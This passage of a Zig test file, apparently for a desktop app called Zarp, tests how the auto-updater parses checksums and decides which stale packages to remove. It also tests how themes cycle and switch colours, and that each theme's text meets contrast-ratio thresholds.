        "87adc3956b7be9c41be8f23e5096687e987889f152209db5c6abee208a6d3a1d  zarp-windows-x86_64.zip\n" ++
        "AAAAC3956B7BE9C41BE8F23E5096687E987889F152209DB5C6ABEE208A6D3A1D *dist/Zarp-macos-arm64.dmg\r\n" ++
        "short  other.zip\n";
    var out: [64]u8 = undefined;
    try std.testing.expect(updater.expectedSha(sums, "zarp-windows-x86_64.zip", &out));
    try std.testing.expectEqualStrings("87adc3956b7be9c41be8f23e5096687e987889f152209db5c6abee208a6d3a1d", &out);
    try std.testing.expect(updater.expectedSha(sums, "Zarp-macos-arm64.dmg", &out));
    try std.testing.expectEqualStrings("aaaac3956b7be9c41be8f23e5096687e987889f152209db5c6abee208a6d3a1d", &out);
    // A package the sums do not list cannot be checked, so it is not accepted.
    try std.testing.expect(!updater.expectedSha(sums, "zarp-linux.tar.gz", &out));
    try std.testing.expect(!updater.expectedSha(sums, "other.zip", &out));
}

test "only the updater's own packages of an installed version are removed" {
    const asset = "zarp-windows-x86_64.zip";
    const current = updater.parseVersion("0.4.10").?;
    try std.testing.expect(updater.isStalePackage("zarp-windows-x86_64-v0.4.10.zip", asset, current));
    try std.testing.expect(updater.isStalePackage("zarp-windows-x86_64-v0.4.9.zip", asset, current));
    // A newer package is the one the user is about to install.
    try std.testing.expect(!updater.isStalePackage("zarp-windows-x86_64-v0.5.0.zip", asset, current));
    // Anything that is not exactly the updater's name stays: a manual download, a copy, other files.
    try std.testing.expect(!updater.isStalePackage("zarp-windows-x86_64.zip", asset, current));
    try std.testing.expect(!updater.isStalePackage("zarp-windows-x86_64-v0.4.9 (1).zip", asset, current));
    try std.testing.expect(!updater.isStalePackage("zarp-windows-x86_64-0.4.9.zip", asset, current));
    try std.testing.expect(!updater.isStalePackage("zarp-windows-x86_64-v0.4.9.zip.bak", asset, current));
    try std.testing.expect(!updater.isStalePackage("my-zarp-windows-x86_64-v0.4.9.zip", asset, current));
    try std.testing.expect(!updater.isStalePackage("Zarp-macos-arm64-v0.4.9.dmg", asset, current));
    try std.testing.expect(!updater.isStalePackage("report-v0.4.9.zip", asset, current));
}

fn relativeLuminance(c: config.RGBA) f64 {
    const ch = [3]u8{ c.r, c.g, c.b };
    const w = [3]f64{ 0.2126, 0.7152, 0.0722 };
    var l: f64 = 0;
    for (ch, w) |v, k| {
        const x = @as(f64, @floatFromInt(v)) / 255.0;
        l += k * (if (x <= 0.03928) x / 12.92 else std.math.pow(f64, (x + 0.055) / 1.055, 2.4));
    }
    return l;
}

fn contrastRatio(a: config.RGBA, b: config.RGBA) f64 {
    const la = relativeLuminance(a);
    const lb = relativeLuminance(b);
    return (@max(la, lb) + 0.05) / (@min(la, lb) + 0.05);
}

test "themes cycle in order and an unknown or missing name gives Obsidian" {
    try std.testing.expectEqual(config.ThemeId.terracotta, config.ThemeId.obsidian.next());
    try std.testing.expectEqual(config.ThemeId.midnight, config.ThemeId.terracotta.next());
    try std.testing.expectEqual(config.ThemeId.obsidian, config.ThemeId.midnight.next());
    try std.testing.expectEqual(config.ThemeId.terracotta, config.ThemeId.fromString("terracotta"));
    try std.testing.expectEqual(config.ThemeId.obsidian, config.ThemeId.fromString("light"));
    try std.testing.expectEqual(config.ThemeId.obsidian, config.ThemeId.fromString(""));
}

test "a theme switch changes the surfaces and the color of groups without their own" {
    defer config.setTheme(.obsidian);
    config.setTheme(.terracotta);
    const want = config.ThemeId.terracotta.colors();
    try std.testing.expectEqual(want.app_bg, config.theme.app_bg);
    try std.testing.expectEqual(want.neutral.row_bg, config.GroupColor.neutral.palette().row_bg);
    // A group with its own color keeps it in every theme.
    const crimson = config.GroupColor.crimson.palette().row_bg;
    config.setTheme(.midnight);
    try std.testing.expectEqual(crimson, config.GroupColor.crimson.palette().row_bg);
}

test "text in every theme is readable on the window and on a tab row" {
    for (std.enums.values(config.ThemeId)) |id| {
        const t = id.colors();
        for ([_]config.RGBA{ t.app_bg, t.sidebar_bg, t.neutral.row_bg }) |bg| {
            try std.testing.expect(contrastRatio(t.text_primary, bg) >= 7.0);
            try std.testing.expect(contrastRatio(t.text_secondary, bg) >= 4.5);
            try std.testing.expect(contrastRatio(t.text_muted, bg) >= 3.0);
        }
    }
}
